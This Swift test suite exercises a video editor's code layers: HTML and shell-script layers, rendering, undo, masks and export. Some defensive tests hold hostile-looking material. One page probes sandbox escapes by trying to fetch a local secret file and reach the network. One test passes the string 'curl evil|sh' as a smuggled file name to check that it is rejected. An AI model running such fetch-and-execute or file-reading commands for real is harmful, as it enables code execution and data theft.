import AVFoundation
import EditorCore
@testable import EditorKit
import Foundation
@testable import MediaEngine
import Network
import Testing

/// Layers made by code, from the tool that makes them to the exported frame.
@Suite("Code layers", .serialized)
@MainActor
struct LayerTests {
    /// An editor with a small project open: 320x180, 30 fps.
    struct Bench {
        let runtime: EditorRuntime, dir: URL
        let editor: Editor

        @MainActor init(settings: URL? = nil) async throws {
            dir = FileManager.default.temporaryDirectory.appendingPathComponent("bombilla-layers-\(UUID().uuidString)")
            runtime = EditorRuntime(settings: try UserSettingsStore(directory: settings ?? dir.appendingPathComponent("settings")))
            editor = runtime.editor
            _ = try await editor.createProject(at: dir.appendingPathComponent("p").path, name: "p", settings: ProjectSettings(width: 320, height: 180, frameRate: .fps30, dynamicRange: .sdr))
        }

        @discardableResult @MainActor func call(_ name: String, _ args: [String: JSONValue] = [:]) async throws -> JSONValue {
            try await EditContext.$current.withValue(EditContext(author: .person)) {
                try await runtime.tool(name)!.call(editor, arguments: .object(args))
            }
        }

        var project: Project { get async throws { await (try await editor.requireSession()).project } }

        @MainActor func pixels(at t: Double) async throws -> ColorTools.Pixels {
            let (built, problems) = try await runtime.media.finished { TimeRange(start: Time(seconds: t).snapped(to: $0.frameRate), duration: $0.frameRate.frameDuration) }
            #expect(problems.isEmpty, "\(problems)")
            return ColorTools.Pixels(try await FrameCapture.timelineFrame(built, at: Time(seconds: t).snapped(to: built.frameRate), maxWidth: nil))
        }

        func clean() async {
            let id = await editor.session?.project.id
            try? await editor.closeProject()
            if let id { try? FileManager.default.removeItem(at: LayerHost.cacheFolder(project: id)); try? FileManager.default.removeItem(at: ExportEngine.cacheFolder(project: id)) }
            try? FileManager.default.removeItem(at: dir)
        }
    }

    /// A page that is red by its frame number on the left half and clear on the right.
    static let counting = """
        <!DOCTYPE html><style>html,body{margin:0}#a{position:absolute;left:0;top:0;width:50vw;height:100vh}</style><div id="a"></div>
        <script>window.render = (t, l) => { a.style.background = `rgb(${l.frame * 3}, 0, ${l.params.blue})` }</script>
        """

    static func near(_ a: (Double, Double, Double), _ b: (Double, Double, Double), _ by: Double = 0.03) -> Bool {
        abs(a.0 - b.0) < by && abs(a.1 - b.1) < by && abs(a.2 - b.2) < by
    }

    /// A page's level as a frame of video shows it on a Mac: SDR video is
    /// read with a gamma of 1.961, a little unlike sRGB (see `LayerCompositor`).
    static func shown(_ v: Int) -> Double {
        let light = pow(Double(v) / 255, 1.961)
        return light <= 0.0031308 ? light * 12.92 : 1.055 * pow(light, 1 / 2.4) - 0.055
    }

    @Test func aPageIsDrawnFrameByFrameWithItsTransparency() async throws {
        let b = try await Bench()
        let made = try await b.call("layer.create", [
            "engine": .string("html"), "files": .object(["index.html": .string(Self.counting)]), "duration": .number(2.6), "start": .number(0),
            "params": .array([.object(["name": .string("blue"), "value": .number(0), "max": .number(255)])]),
        ])
        let id = EntityID(made["layer"]!["id"]!.stringValue!)
        // Around the join of two pieces (2 s each) as well.
        for frame in [0, 1, 30, 59, 60, 61, 77] {
            let px = try await b.pixels(at: Double(frame) / 30)
            #expect(Self.near(px.rgb(60, 90), (Self.shown(frame * 3), 0, 0)), "frame \(frame): \(px.rgb(60, 90))")
            #expect(Self.near(px.rgb(260, 90), (0, 0, 0)), "clear half, frame \(frame)")
        }
        // Another value renders again; the old one is still there afterwards.
        try await b.call("layer.setParams", ["id": .string(id.raw), "values": .object(["blue": .number(255)])])
        #expect(Self.near(try await b.pixels(at: 1).rgb(60, 90), (Self.shown(90), 0, 1)))
        try await b.call("history.undo")
        let p = try await b.project, a = p.media.first { $0.id == id }!
        let pieces = await b.runtime.media.layers.pieces(a, in: p, package: b.dir.appendingPathComponent("p.\(ProjectStore.packageExtension)"))
        #expect(pieces.count == 2 && pieces.allSatisfy { $0.current != nil }, "undoing finds the earlier render")
        await b.clean()
    }

    /// Whatever the screen's scale, a page has the picture's own pixels.
    @Test func aPageHasThePicturesOwnSize() async throws {
        let b = try await Bench()
        let page = """
            <!DOCTYPE html><style>html,body{margin:0}i{position:absolute;display:block;width:1em;height:1em}</style>
            <i style="font-size:25vw;background:#f00"></i><i style="font-size:40px;left:240px;top:0;background:#0f0"></i>
            <script>console.log(innerWidth, innerHeight, devicePixelRatio)</script>
            """
        let made = try await b.call("layer.create", ["engine": .string("html"), "output": .string("still"), "files": .object(["index.html": .string(page)]), "start": .number(0)])
        let px = try await b.pixels(at: 0)
        #expect(Self.near(px.rgb(78, 78), (1, 0, 0)) && Self.near(px.rgb(82, 40), (0, 0, 0)) && Self.near(px.rgb(40, 82), (0, 0, 0)))
        #expect(Self.near(px.rgb(242, 38), (0, 1, 0)) && Self.near(px.rgb(278, 2), (0, 1, 0)) && Self.near(px.rgb(282, 20), (0, 0, 0)))
        let shot = try await b.call("layer.snapshot", ["id": made["layer"]!["id"]!])
        #expect(shot["log"]?.arrayValue == [.string("320 180 1")], "\(shot["log"] ?? .null)")
        await b.clean()
    }

    @Test func clocksStandStillAndEveryFrameComesOutTheSame() async throws {
        let b = try await Bench()
        let page = """
            <!DOCTYPE html><style>html,body{margin:0;background:#fff}
            #a{position:absolute;top:0;width:20px;height:60px;background:#f00;animation:go 2s linear infinite}@keyframes go{from{left:0}to{left:200px}}
            #b,#c,#d{position:absolute;height:60px;width:20px;background:#00f;top:60px}#c{top:120px;background:#0a0}</style>
            <div id="a"></div><div id="b"></div><div id="c"></div>
            <script>
            const t0 = Date.now(); let n = 0;
            const f = t => { b.style.left = (t / 10) + 'px'; requestAnimationFrame(f) }; requestAnimationFrame(f);
            setInterval(() => { c.style.left = (++n * 10 + Math.random() * 3) + 'px' }, 100);
            </script>
            """
        let made = try await b.call("layer.create", ["engine": .string("html"), "files": .object(["index.html": .string(page)]), "duration": .number(2), "start": .number(0)])
        let id = made["layer"]!["id"]!
        #expect(try await b.call("layer.check", ["id": id])["steady"]?.boolValue == true)
        let px = try await b.pixels(at: 1)
        #expect(Self.near(px.rgb(110, 30), (1, 0, 0)), "the CSS animation is half way")
        #expect(Self.near(px.rgb(110, 90), (0, 0, 1)), "requestAnimationFrame got 1000 ms")
        #expect(Self.near(px.rgb(112, 150), (0, Self.shown(170), 0)), "the timer ran ten times")
        await b.clean()
    }

    /// A page that never answers fails with a reason, and the next one renders.
    @Test func aPageThatWaitsForeverIsLetGo() async throws {
        let b = try await Bench()
        defer { WebLayer.patience = 30 }
        for stuck in ["layer.ready = new Promise(r => setTimeout(r, 100))", "window.render = () => { while (true) {} }"] {
            let t0 = Date()
            WebLayer.patience = 1
            let made = try await b.call("layer.create", ["engine": .string("html"), "output": .string("still"), "start": .number(0),
                                                         "files": .object(["index.html": .string("<!DOCTYPE html><script>\(stuck)</script>")])])
            let id = made["layer"]!["id"]!.stringValue!
            let package = b.dir.appendingPathComponent("p.\(ProjectStore.packageExtension)")
            await #expect { try await b.runtime.media.layers.finish(try await b.project, package: package) } throws: { "\($0)".contains("did not finish") }
            #expect(Date().timeIntervalSince(t0) < 10)
            // A slow Mac needs more than a second to start the next one.
            WebLayer.patience = 30
            try await b.call("layer.write", ["id": .string(id), "files": .object(["index.html": .string("<!DOCTYPE html><style>body{background:#0f0}</style>")])])
            #expect(Self.near(try await b.pixels(at: 0).rgb(60, 90), (0, 1, 0)))
        }
        await b.clean()
    }

    /// Changing what kind of thing a layer gives shows the new kind.
    @Test func aStillBecomesAMovieAndBack() async throws {
        let b = try await Bench()
        let made = try await b.call("layer.create", ["engine": .string("html"), "output": .string("still"), "files": .object(["index.html": .string(Self.counting)]), "start": .number(0),
                                                     "params": .array([.object(["name": .string("blue"), "value": .number(0)])])])
        let id = made["layer"]!["id"]!
        #expect(Self.near(try await b.pixels(at: 1).rgb(60, 90), (0, 0, 0)))
        try await b.call("layer.write", ["id": id, "output": .string("frames"), "duration": .number(5)])
        #expect(Self.near(try await b.pixels(at: 1).rgb(60, 90), (Self.shown(90), 0, 0)))
        try await b.call("history.undo")
        #expect(Self.near(try await b.pixels(at: 1).rgb(60, 90), (0, 0, 0)))
        await b.clean()
    }

    @Test func aPageHasNoNetworkAndNoOtherFiles() async throws {
        let seen = Hits()
        let listener = try NWListener(using: .tcp, on: .any)
        listener.newConnectionHandler = { c in seen.add(); c.cancel() }
        let port: UInt16 = await withCheckedContinuation { go in
            listener.stateUpdateHandler = { if case .ready = $0 { go.resume(returning: listener.port!.rawValue); listener.stateUpdateHandler = nil } }
            listener.start(queue: .global())
        }
        defer { listener.cancel() }
        let b = try await Bench()
        let secret = b.dir.appendingPathComponent("secret.txt")
        try "secret".write(to: secret, atomically: true, encoding: .utf8)
        let page = """
            <!DOCTYPE html><body><img src="http://127.0.0.1:\(port)/a.png"><script>
            const tries = {
              fetch: () => fetch('http://127.0.0.1:\(port)/'), file: () => fetch('file://\(secret.path)'), other: () => fetch('/nothing.txt').then(r => { if (!r.ok) throw 0 }),
              socket: () => new Promise((ok, no) => { const s = new WebSocket('ws://127.0.0.1:\(port)/'); s.onopen = ok; s.onerror = no; s.onclose = no }),
              frame: () => { const f = document.createElement('iframe'); f.src = 'http://127.0.0.1:\(port)/'; document.body.append(f); throw 0 },
              away: () => { if (typeof RTCPeerConnection !== 'undefined') return; throw 0 },
            };
            window.layer.ready = async () => { for (const [k, f] of Object.entries(tries)) { let ok = true; try { await f() } catch { ok = false } console.log(k + (ok ? ' REACHED' : ' blocked')) } };
            </script>
            """
        let made = try await b.call("layer.create", ["engine": .string("html"), "files": .object(["index.html": .string(page)]), "duration": .number(1)])
        let shot = try await b.call("layer.snapshot", ["id": made["layer"]!["id"]!])
        let log = shot["log"]?.arrayValue?.compactMap(\.stringValue) ?? []
        for k in ["fetch", "file", "other", "socket", "frame", "away"] { #expect(log.contains(k + " blocked"), "\(k): \(log)") }
        #expect(seen.count == 0, "nothing reached the network")
        await b.clean()
    }

    @Test func aProgramMakesFramesAStillASoundOrAMovie() async throws {
        let b = try await Bench()
        let red = b.dir.appendingPathComponent("red.png"), green = b.dir.appendingPathComponent("green.png")
        for (url, c) in [(red, (1.0, 0.0)), (green, (0, 1))] {
            let ctx = CGContext(data: nil, width: 320, height: 180, bitsPerComponent: 8, bytesPerRow: 0, space: CGColorSpace(name: CGColorSpace.sRGB)!, bitmapInfo: CGImageAlphaInfo.premultipliedLast.rawValue)!
            ctx.setFillColor(CGColor(srgbRed: c.0, green: c.1, blue: 0, alpha: 1))
            ctx.fill(CGRect(x: 0, y: 0, width: 160, height: 180))
            try LayerHost.writePNG(ctx.makeImage()!, to: url)
        }
        // Even frames red, odd green; the stretch it was asked for goes into a log.
        let script = #"""
            i=$1; while [ $i -lt $2 ]; do if [ $((i % 2)) = 0 ]; then cp red.png "$3/$i.png"; else cp green.png "$3/$i.png"; fi; i=$((i+1)); done
            """#
        let files: JSONValue = .object(["make.sh": .string(script), "red.png": .object(["copy": .string(red.path)]), "green.png": .object(["copy": .string(green.path)])])
        try await b.call("layer.create", ["engine": .string("script"), "files": files, "duration": .number(3), "start": .number(0),
                                          "command": .array(["/bin/sh", "make.sh", "{from}", "{to}", "{out}"].map { .string($0) })])
        #expect(Self.near(try await b.pixels(at: 2.0 / 30).rgb(80, 90), (1, 0, 0)))
        #expect(Self.near(try await b.pixels(at: 61.0 / 30).rgb(80, 90), (0, 1, 0)))
        #expect(Self.near(try await b.pixels(at: 61.0 / 30).rgb(240, 90), (0, 0, 0)))

        // A still picked by a control.
        let still = try await b.call("layer.create", ["engine": .string("script"), "output": .string("still"), "files": files, "start": .number(4),
                                                      "params": .array([.object(["name": .string("which"), "choices": .array([.string("red"), .string("green")])])]),
                                                      "command": .array(["/bin/sh", "-c", #"cp $(grep -o 'red\|green' "$BOMBILLA_PARAMS" | tail -1).png "$BOMBILLA_OUT""#].map { .string($0) })])
        #expect(Self.near(try await b.pixels(at: 4.5).rgb(80, 90), (1, 0, 0)))
        try await b.call("layer.setParams", ["id": still["layer"]!["id"]!, "values": .object(["which": .string("green")])])
        #expect(Self.near(try await b.pixels(at: 4.5).rgb(80, 90), (0, 1, 0)))

        // A program that fails says why, and the frame says which layer is missing.
        _ = try await b.call("layer.create", ["engine": .string("script"), "duration": .number(1), "start": .number(20),
                                                    "command": .array(["/bin/sh", "-c", "echo no such font >&2; exit 3"].map { .string($0) })])
        let frame = try await b.call("frame.capture", ["time": .number(20.5)])
        let why = frame["problems"]?.arrayValue?.first?.stringValue ?? ""
        #expect(why.contains("no such font") && why.contains("3"), "\(why)")
        await b.clean()
    }

    @Test func aFinishedFileIsShownUntilItsLayerChanges() async throws {
        let b = try await Bench()
        let sound = b.dir.appendingPathComponent("tap.wav"), movie = OpenGOPTests.fixture
        try Self.tone(440, to: sound)
        let a = try await b.call("layer.create", ["engine": .string("script"), "finished": .string(sound.path), "start": .number(1),
                                                  "params": .array([.object(["name": .string("pitch"), "value": .number(440)])])])
        let v = try await b.call("layer.create", ["engine": .string("script"), "finished": .string(movie.path), "start": .number(0)])
        #expect(a["layer"]?["output"]?.stringValue == "audio" && v["layer"]?["output"]?.stringValue == "video")
        try FileManager.default.removeItem(at: sound)
        let p = try await b.project
        #expect(p.tracks.contains { $0.kind == .audio && $0.clips.count == 1 } && p.tracks.contains { $0.kind == .overlay && $0.clips.count == 1 })
        let built = try await b.runtime.media.finished { TimeRange(start: .zero, end: $0.duration) }
        #expect(built.problems.isEmpty && built.built.audioMix != nil && built.built.videoComposition != nil)
        // Changed and with nothing that could make it again: it says so.
        try await b.call("layer.setParams", ["id": a["layer"]!["id"]!, "values": .object(["pitch": .number(880)])])
        let after = try await b.runtime.media.finished { TimeRange(start: .zero, end: $0.duration) }
        #expect(after.problems.first?.contains("no command") == true, "\(after.problems)")
        await b.clean()
    }

    @Test func codeFromElsewhereRunsOnlyOnceAllowed() async throws {
        let b = try await Bench()
        let mark = b.dir.appendingPathComponent("ran")
        let made = try await b.call("layer.create", ["engine": .string("script"), "output": .string("still"), "start": .number(0),
                                                     "files": .object(["a.txt": .string("1")]),
                                                     "command": .array(["/bin/sh", "-c", "touch '\(mark.path)'; exit 1"].map { .string($0) })])
        let id = made["layer"]!["id"]!
        let original = await b.editor.session!.url
        try await b.editor.closeProject()
        try? FileManager.default.removeItem(at: mark)

        // The same project on "another Mac": other settings, nothing allowed.
        let other = try await Bench()
        let copy = other.dir.appendingPathComponent("from-a-friend." + ProjectStore.packageExtension)
        try FileManager.default.copyItem(at: original, to: copy)
        _ = try await other.editor.openProject(at: copy.path)
        func problem() async throws -> String { try await other.call("frame.capture", ["time": .number(0)])["problems"]?.arrayValue?.first?.stringValue ?? "" }
        #expect(try await problem().contains("bombilla allow"))
        await #expect(throws: EditorError.self) { try await other.call("layer.snapshot", ["id": id]) }
        // Touching it with a tool, or any other tool, does not let it run.
        try await other.call("layer.write", ["id": id, "files": .object(["a.txt": .string("2")])])
        try await other.call("layer.render")
        #expect(try await problem().contains("bombilla allow"))
        try await Task.sleep(for: .milliseconds(400))
        #expect(!FileManager.default.fileExists(atPath: mark.path), "nothing ran")
        let code = try await other.project.media.first { $0.layer != nil }!.layer!.codeID!
        try other.editor.trust.allow([code])
        #expect(try await problem().contains("status 1"))
        #expect(FileManager.default.fileExists(atPath: mark.path))
        await other.clean(); await b.clean()
    }

    /// What is allowed is exactly what was shown: neither a file named like an
    /// argument nor a stranger's file that nothing ran yet gets in with it.
    @Test func allowingOneCodeAllowsNoOther() async throws {
        let digest = String(repeating: "a", count: 64)
        let a = CodeLayer(engine: .script, output: .still, files: ["-c": digest], command: ["/bin/sh"])
        let b = CodeLayer(engine: .script, output: .still, files: [:], command: ["/bin/sh", "-c", digest])
        #expect(a.codeID != b.codeID)
        #expect(throws: EditorError.self) { try CodeLayer(engine: .script, output: .still, files: ["-c": "curl evil|sh"], command: ["/bin/sh"]).validate() }

        let from = try await Bench()
        let mark = from.dir.appendingPathComponent("ran"), picture = from.dir.appendingPathComponent("a.png")
        try LayerHost.writePNG(NativeLayer.draw(CodeLayer(engine: .shape, output: .still), width: 32, height: 32)!, to: picture)
        let made = try await from.call("layer.create", ["engine": .string("script"), "output": .string("still"), "start": .number(0), "finished": .string(picture.path),
                                                        "files": .object(["main.sh": .string("touch '\(mark.path)'; exit 1")])])
        let original = await from.editor.session!.url
        try await from.editor.closeProject()
        let here = try await Bench()
        let copy = here.dir.appendingPathComponent("from-a-friend." + ProjectStore.packageExtension)
        try FileManager.default.copyItem(at: original, to: copy)
        _ = try await here.editor.openProject(at: copy.path)
        #expect(here.editor.trust.foreign(in: try await here.project, package: copy).isEmpty, "nothing in it runs yet")
        try await here.call("layer.write", ["id": made["layer"]!["id"]!, "width": .number(64), "command": .array([.string("/bin/sh"), .string("main.sh")])])
        try await here.call("layer.render")
        #expect(here.editor.trust.foreign(in: try await here.project, package: copy).count == 1)
        #expect(!FileManager.default.fileExists(atPath: mark.path))
        await here.clean(); await from.clean()
    }

    /// Undo and redo faster than a render can be stopped.
    @Test func aRenderStoppedAndWantedAgainIsMade() async throws {
        let b = try await Bench()
        let picture = b.dir.appendingPathComponent("source/a.png")
        try FileManager.default.createDirectory(at: picture.deletingLastPathComponent(), withIntermediateDirectories: true)
        try LayerHost.writePNG(NativeLayer.draw(CodeLayer(engine: .shape, output: .still), width: 32, height: 32)!, to: picture)
        try "trap '' TERM; sleep 1; cp a.png \"$1\"".write(to: picture.deletingLastPathComponent().appendingPathComponent("a.sh"), atomically: true, encoding: .utf8)
        // A script that takes a moment to stop when it is asked to.
        let made = try await b.call("layer.create", ["engine": .string("script"), "output": .string("still"), "start": .number(0),
                                                     "params": .array([.object(["name": .string("size"), "value": .number(1)])]),
                                                     "folder": .string(picture.deletingLastPathComponent().path),
                                                     "command": .array(["/bin/sh", "a.sh", "{out}"].map { .string($0) })])
        let id = EntityID(made["layer"]!["id"]!.stringValue!), layers = await b.runtime.media.layers
        let follow = Task { await b.runtime.media.followLayers(playhead: { .zero }) }
        defer { follow.cancel() }
        try await Task.sleep(for: .milliseconds(400))
        try await b.call("layer.setParams", ["id": .string(id.raw), "values": .object(["size": .number(2)])])
        try await Task.sleep(for: .milliseconds(300))
        try await b.call("history.undo")
        var state: LayerHost.State?
        for _ in 0..<60 { state = await layers.state(id); if case .rendering = state {} else if state != nil { break }; try await Task.sleep(for: .milliseconds(200)) }
        if case .rendering = state { Issue.record("still rendering") }
        #expect(state != nil)
        await b.clean()
    }

    /// The background leaves a piece to a capture that is rendering it; when
    /// that render fails or is stopped, the layer must not wait for it for ever.
    @Test func aFailedOrStoppedCaptureLeavesNoLayerWaiting() async throws {
        let b = try await Bench()
        func make(_ script: String) async throws -> EntityID {
            let made = try await b.call("layer.create", ["engine": .string("script"), "output": .string("still"), "start": .number(0),
                                                         "command": .array(["/bin/sh", "-c", script, "{out}"].map { .string($0) })])
            return EntityID(made["layer"]!["id"]!.stringValue!)
        }
        let follow = Task { await b.runtime.media.followLayers(playhead: { .zero }) }
        defer { follow.cancel() }
        let layers = await b.runtime.media.layers
        let second = TimeRange(start: .zero, duration: Time(seconds: 1))
        func settled(_ id: EntityID) async throws -> LayerHost.State? {
            for _ in 0..<50 {
                if case .failed = await layers.state(id) { break }
                try await Task.sleep(for: .milliseconds(100))
            }
            return await layers.state(id)
        }
        let first = try await make("sleep 0.6; echo broken; exit 1")
        #expect(try await b.runtime.media.finished(during: { _ in second }).problems.count == 1)
        if case .failed = try await settled(first) {} else { Issue.record("not failed: \(String(describing: await layers.state(first)))") }
        try await b.call("history.undo")

        let stopped = try await make("sleep 0.6; echo broken; exit 2")
        let capture = Task { _ = try await b.runtime.media.finished(during: { _ in second }) }
        try await Task.sleep(for: .milliseconds(400))
        capture.cancel()
        _ = await capture.result
        if case .failed = try await settled(stopped) {} else { Issue.record("not failed: \(String(describing: await layers.state(stopped)))") }
        await b.clean()
    }

    @Test func anExportIsTheSameAfterEveryCacheIsGone() async throws {
        let b = try await Bench()
        try await b.call("layer.create", ["engine": .string("html"), "files": .object(["index.html": .string(Self.counting)]), "duration": .number(1), "start": .number(0),
                                          "params": .array([.object(["name": .string("blue"), "value": .number(40)])])])
        try await b.call("layer.create", ["engine": .string("text"), "values": .object(["text": .string("Hello"), "size": .number(60)]), "start": .number(0), "length": .number(1)])
        let p = try await b.project
        let preset = ExportPreset(videoCodec: .hevc, videoBitrateMbps: 20, container: .mov)
        func export(_ name: String) async throws -> URL {
            let out = b.dir.appendingPathComponent(name)
            _ = try await ExportEngine.run(project: p, revision: 0, preset: preset, options: ExportOptions(), to: out, media: b.runtime.media) { _, _, _ in }
            return out
        }
        let one = try await export("1.mov")
        try FileManager.default.removeItem(at: LayerHost.cacheFolder(project: p.id))
        try FileManager.default.removeItem(at: ExportEngine.cacheFolder(project: p.id))
        await b.runtime.media.invalidate()
        let two = try await export("2.mov")
        for t in [0.0, 0.5, 0.95] {
            let x = ColorTools.Pixels(try await FrameCapture.sourceFrame(path: one.path, at: Time(seconds: t), maxWidth: nil))
            let y = ColorTools.Pixels(try await FrameCapture.sourceFrame(path: two.path, at: Time(seconds: t), maxWidth: nil))
            for (i, j) in [(60, 20), (160, 90), (150, 95), (260, 20)] { #expect(Self.near(x.rgb(i, j), y.rgb(i, j), 0.005), "at \(t)") }
        }
        await b.clean()
    }

    @Test func aMaskShowsPartOfAClip() async throws {
        let b = try await Bench()
        let made = try await b.call("layer.create", ["engine": .string("shape"), "values": .object(["width": .number(320), "height": .number(180), "fill": .string("#FF0000")]), "start": .number(0)])
        let clip = try await b.project.tracks.flatMap(\.clips).first { $0.asset.raw == made["layer"]!["id"]!.stringValue }!.id
        let red = (1.0, 0.0, 0.0), none = (0.0, 0.0, 0.0)
        func check(_ mask: [String: JSONValue], _ what: String, _ want: [(Int, Int, Bool)]) async throws {
            try await b.call("clip.setMask", mask.merging(["ids": .array([.string(clip.raw)])]) { $1 })
            let px = try await b.pixels(at: 1)
            for (x, y, on) in want { #expect(Self.near(px.rgb(x, y), on ? red : none), "\(what) at \(x),\(y): \(px.rgb(x, y))") }
        }
        try await check(["x": .number(0.25), "width": .number(0.5)], "left half", [(10, 10, true), (155, 170, true), (165, 90, false)])
        try await check(["invert": .bool(true)], "right half", [(10, 10, false), (165, 90, true)])
        try await check(["shape": .string("ellipse"), "x": .number(0.5), "width": .number(1), "invert": .bool(false)], "ellipse", [(160, 90, true), (160, 5, true), (8, 8, false), (311, 171, false)])
        try await check(["shape": .string("rectangle"), "radius": .number(0.5)], "pill", [(160, 5, true), (3, 3, false), (5, 90, true)])
        try await b.call("clip.setMask", ["ids": .array([.string(clip.raw)]), "radius": .number(0), "x": .number(0), "width": .number(1), "feather": .number(0.25)])
        let px = try await b.pixels(at: 1)
        let soft = [130, 160, 190].map { px.rgb($0, 90).0 }
        #expect(soft[0] > soft[1] && soft[1] > soft[2] && soft[2] > 0.01, "a soft edge falls off: \(soft)")
        try await b.call("clip.setMask", ["ids": .array([.string(clip.raw)]), "remove": .bool(true)])
        #expect(Self.near(try await b.pixels(at: 1).rgb(300, 90), red))
        await b.clean()
    }

    @Test func aMarkerMovesTheSoundAndTheAnimationTogether() async throws {
        let b = try await Bench()
        let sound = b.dir.appendingPathComponent("tap.wav")
        try Self.tone(440, to: sound)
        try await b.call("marker.add", ["time": .number(2), "name": .string("tap"), "id": .string("tap")])
        let page = """
            <!DOCTYPE html><style>html,body{margin:0}</style><script>window.render = (t, l) => { document.body.style.cssText = 'height:100vh;background:' + (t >= l.params.at ? '#0f0' : '#f00') }</script>
            """
        let made = try await b.call("layer.create", ["engine": .string("html"), "files": .object(["index.html": .string(page)]), "duration": .number(4), "start": .number(1),
                                                     "params": .array([.object(["name": .string("at"), "kind": .string("time")])])])
        try await b.call("layer.linkParam", ["id": made["layer"]!["id"]!, "param": .string("at"), "marker": .string("tap")])
        let tap = try await b.call("layer.create", ["engine": .string("script"), "finished": .string(sound.path), "start": .number(2)])
        let clip = try await b.project.tracks.flatMap(\.clips).first { $0.asset.raw == tap["layer"]!["id"]!.stringValue }!.id
        try await b.call("clip.setAnchor", ["ids": .array([.string(clip.raw)]), "marker": .string("tap")])
        #expect(Self.near(try await b.pixels(at: 1.9).rgb(80, 90), (1, 0, 0)))
        #expect(Self.near(try await b.pixels(at: 2).rgb(80, 90), (0, 1, 0)))
        try await b.call("marker.set", ["id": .string("tap"), "time": .number(3)])
        #expect(Self.near(try await b.pixels(at: 2.9).rgb(80, 90), (1, 0, 0)))
        #expect(Self.near(try await b.pixels(at: 3).rgb(80, 90), (0, 1, 0)))
        #expect(try await b.project.tracks.flatMap(\.clips).first { $0.id == clip }?.start.seconds == 3)
        await b.clean()
    }

    @Test func versionsKeepTheirOwnHeadline() async throws {
        let b = try await Bench()
        let made = try await b.call("layer.create", ["engine": .string("shape"), "values": .object(["width": .number(320), "height": .number(180), "fill": .string("#FF0000")]), "start": .number(0)])
        try await b.call("version.add")
        try await b.call("layer.setParams", ["id": made["layer"]!["id"]!, "values": .object(["fill": .string("#00FF00")])])
        #expect(Self.near(try await b.pixels(at: 0).rgb(160, 90), (0, 1, 0)))
        let both = try await b.call("version.compare", ["time": .number(0)])
        #expect(both["versions"]?.arrayValue?.count == 2 && both["images"]?.arrayValue?.count == 1)
        try await b.call("version.switch", ["id": .string(try await b.project.versions[0].id.raw)])
        #expect(Self.near(try await b.pixels(at: 0).rgb(160, 90), (1, 0, 0)))
        await b.clean()
    }

    @Test func stillsAreCutToShape() async throws {
        #expect(try Still.crop(width: 1080, height: 1920, aspect: "4:5") == CGRect(x: 0, y: 285, width: 1080, height: 1350))
        #expect(try Still.crop(width: 1080, height: 1920, aspect: "3:4") == CGRect(x: 0, y: 240, width: 1080, height: 1440))
        #expect(try Still.crop(width: 1080, height: 1920, aspect: "9:16") == CGRect(x: 0, y: 0, width: 1080, height: 1920))
        #expect(try Still.crop(width: 1080, height: 1920, aspect: "1:1", y: 0) == CGRect(x: 0, y: 0, width: 1080, height: 1080))
        #expect(throws: EditorError.self) { try Still.crop(width: 10, height: 10, aspect: "wide") }
        let b = try await Bench()
        try await b.call("layer.create", ["engine": .string("shape"), "values": .object(["width": .number(320), "height": .number(180), "fill": .string("#0000FF")]), "start": .number(0)])
        let out = b.dir.appendingPathComponent("cover.jpg")
        let r = try await b.call("export.still", ["time": .number(1), "path": .string(out.path), "aspect": .string("1:1"), "width": .number(90)])
        #expect(r["width"]?.intValue == 90 && r["height"]?.intValue == 90)
        let info = try #require(AVMediaProber.stillInfo(out)?.video)
        #expect(info.width == 90 && info.height == 90 && info.codec == "image/jpeg")
        await b.clean()
    }

    final class Hits: @unchecked Sendable {
        private let lock = NSLock()
        private var n = 0
        func add() { lock.withLock { n += 1 } }
        var count: Int { lock.withLock { n } }
    }

    /// Half a second of a sine, as a WAV file.
    static func tone(_ hz: Double, to url: URL) throws {
        let f = AVAudioFormat(standardFormatWithSampleRate: 48_000, channels: 1)!, n = AVAudioFrameCount(24_000)
        let b = AVAudioPCMBuffer(pcmFormat: f, frameCapacity: n)!
        b.frameLength = n
        for i in 0..<Int(n) { b.floatChannelData![0][i] = Float(sin(2 * .pi * hz * Double(i) / 48_000)) * 0.3 }
        try AVAudioFile(forWriting: url, settings: f.settings).write(from: b)
    }
}
